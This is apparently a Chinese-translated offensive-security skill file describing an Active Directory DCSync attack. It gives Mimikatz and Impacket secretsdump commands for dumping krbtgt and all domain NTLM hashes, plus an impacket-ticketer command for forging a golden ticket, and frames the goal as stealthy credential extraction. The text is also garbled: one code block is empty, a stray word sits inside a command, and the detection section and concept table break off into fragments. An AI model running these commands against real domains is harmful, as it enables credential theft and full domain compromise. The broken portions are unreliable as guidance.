---
name: ad-dcsync-attack
title: Active Directory DCSync 攻击
description: 利用 Active Directory 复制权限（DS-Replication-Get-Changes）实施 DCSync 攻击，使攻击者能够冒充域控制器，并在无需在域控上执行代码的情况下导出密码哈希（例如用于黄金票据的 krbtgt 哈希）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [dcsync, active-directory, mimikatz, credential-dumping, red-teaming, privilege-escalation]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/ad-dcsync-attack/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Active Directory DCSync 攻击

## 使用场景
- 当攻击者已攻陷拥有高权限 `DS-Replication-Get-Changes` 与 `DS-Replication-Get-Changes-All` 权限的账户或组时（通常是 Domain Admins 或被恶意委派的账户）。
- 为了通过网络直接从 Active Directory 中隐蔽地导出 NTLM 哈希（包括 `krbtgt` 账户哈希），从而避免需要在域控制器上直接执行代码或投放恶意软件。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于捕获发现与证据的文档模板

## 工作流程

### 阶段 1：识别目标（krbtgt）与访问权限

```bash
# ```

### 阶段 2：通过 Mimikatz 执行（Windows）

```text
# privilege::debug
lsadump::dcsync /domain:lab.local /user:krbtgt

# lsadump::dcsync /domain:lab.local /all /csv
```

### 阶段 3：通过 Impacket 执行（Linux/网络）

```bash
# impacket-secretsdump -just-dc-user krbtgt lab.local/administrator:Password123@10.10.10.10

# beautifully impacket-secretsdump lab.local/administrator:Password123@10.10.10.10
```

### 阶段 4：利用导出的材料（黄金票据）

```bash
# impacket-ticketer -nthash <KRBTGT_NTLM_HASH> -domain-sid <DOMAIN_SID> -domain lab.local Administrator
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify Rights ] --> B{Possess Rights ]}
    B -->|Yes| C[Execute DCSync ]
    B -->|No| D[Escalate Privileges ]
    C --> E[Extract Hashes ]
```

## 🔵 蓝队检测与防御
- **监控目录复制事件**：**审查复制权限的 ACL（BloodHound / ADAC）**：**网络分段与监控**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
AD DCSync 攻击 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- AdSecurity：[Mimikatz DCSync 的用法、利用与检测](https://adsecurity.org/?p=1729)
- HackTricks：[DCSync](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/dcsync)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/ad-dcsync-attack/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
